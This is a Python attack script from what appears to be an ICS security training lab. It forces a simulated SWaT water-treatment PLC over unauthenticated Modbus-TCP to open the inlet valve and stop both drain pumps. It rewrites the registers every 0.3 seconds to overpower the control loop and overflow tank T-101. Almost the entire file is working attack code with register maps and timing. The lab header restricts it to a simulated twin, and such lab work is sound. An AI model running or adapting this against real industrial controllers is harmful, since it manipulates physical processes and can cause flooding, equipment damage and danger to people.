#!/usr/bin/env python3
# -----------------------------------------------------------------------------
# IoT-SimLab security lab -- Attack 1: Unauthorized Command Injection
#
# MITRE ATT&CK for ICS:
#   T0855 Unauthorized Command Message
#   T0831 Manipulation of Control
#   (Impact) T0826 Loss of Availability / tank overflow
#
# Run ONLY from the PCN-only `attacker` container against the SWaT twin you run
# yourself. Never against real OT.
# -----------------------------------------------------------------------------
"""Attack 1 -- force PLC1 actuators to overflow raw-water tank T-101.

Idea
----
Modbus-TCP on the SWaT PLCs is unauthenticated. Actuators are holding registers
(write FC06/FC16), uint16: 1 = Stopped/Closed, 2 = Running/Open. On PLC1:

  reg 0 = P-101 (pump T-101 -> P2, drains the tank)
  reg 1 = P-102 (standby pump, drains the tank)
  reg 2 = MV-101 (raw-water inlet valve, fills the tank)

We force the inlet valve OPEN and both outlet pumps STOPPED, so T-101 fills and
never drains. The PLC control loop re-closes MV-101 above the H level (800 mm)
once per second, so we rewrite every ~0.3 s to out-race it. LIT-101 climbs past
H (800) and HH (1200) toward the 1360 mm tank height -> overflow.

This is a physical-impact attack (Manipulation of Control), the classic SWaT
"overflow T-101" scenario.

Usage (inside the attacker container, in /app/security-lab/attacks)
-------------------------------------------------------------------
    python3 attack1_command_injection.py --duration 120
    python3 attack1_command_injection.py --duration 120 --restore
"""

from __future__ import annotations

import argparse
import time

import swat_modbus as mb

PLC1 = "192.168.1.10"
PORT = 502
REG_P101, REG_P102, REG_MV101 = 0, 1, 2
OPEN, CLOSED = 2, 1  # uint16 state codes


def inject(host: str, port: int, interval: float, duration: float) -> int:
    writes = 0
    deadline = time.time() + duration
    while time.time() < deadline:
        try:
            mb.write_single_register(host, port, REG_MV101, OPEN)    # inlet OPEN
            mb.write_single_register(host, port, REG_P101, CLOSED)   # outlet OFF
            mb.write_single_register(host, port, REG_P102, CLOSED)   # outlet OFF
            writes += 3
        except mb.ModbusError as exc:
            print(f"[!] write rejected by target: exception code {exc.code}")
        except OSError as exc:
            print(f"[!] cannot reach {host}:{port}: {exc}")
            return writes
        time.sleep(interval)
    return writes


def restore(host: str, port: int) -> None:
    # Return actuators to their documented initial state and let Auto control resume.
    mb.write_single_register(host, port, REG_MV101, CLOSED)
    mb.write_single_register(host, port, REG_P101, CLOSED)
    mb.write_single_register(host, port, REG_P102, CLOSED)
    print("[*] Restored MV-101/P-101/P-102 to their initial state.")


def main() -> None:
    p = argparse.ArgumentParser(description="Attack 1: Modbus command injection (T-101 overflow).")
    p.add_argument("--host", default=PLC1, help="target PLC1 IP (default: %(default)s)")
    p.add_argument("--port", type=int, default=PORT)
    p.add_argument("--duration", type=float, default=120.0, help="seconds to hold the attack")
    p.add_argument("--interval", type=float, default=0.3, help="seconds between write bursts")
    p.add_argument("--restore", action="store_true", help="reset actuators afterwards")
    args = p.parse_args()

    print("=" * 70)
    print(" Attack 1 -- Unauthorized Command Injection (MITRE T0855 / T0831)")
    print("=" * 70)
    print(f"[*] Target        : {args.host}:{args.port} (PLC1, stage P1)")
    print(f"[*] Technique     : force MV-101 OPEN + P-101/P-102 STOPPED")
    print(f"[*] Expected impact: T-101 fills, LIT-101 climbs past HH (1200) -> overflow")
    try:
        before = mb.read_sensor(args.host, args.port, 100)  # LIT-101 input register
        print(f"[*] LIT-101 before: {before:.1f} mm")
    except OSError as exc:
        print(f"[!] could not reach PLC1 ({exc}). Is the lab up? Are you on pcn_net?")
        return

    print(f"[*] Injecting for {args.duration:.0f}s (every {args.interval:.2f}s). "
          f"Watch LIT-101 on the dashboard.")
    writes = inject(args.host, args.port, args.interval, args.duration)

    try:
        after = mb.read_sensor(args.host, args.port, 100)
        print(f"[*] LIT-101 after : {after:.1f} mm")
    except OSError:
        pass
    print(f"[+] Sent {writes} accepted register writes. "
          f"If these succeeded, the PLC accepted unauthenticated commands.")
    if args.restore:
        restore(args.host, args.port)


if __name__ == "__main__":
    main()
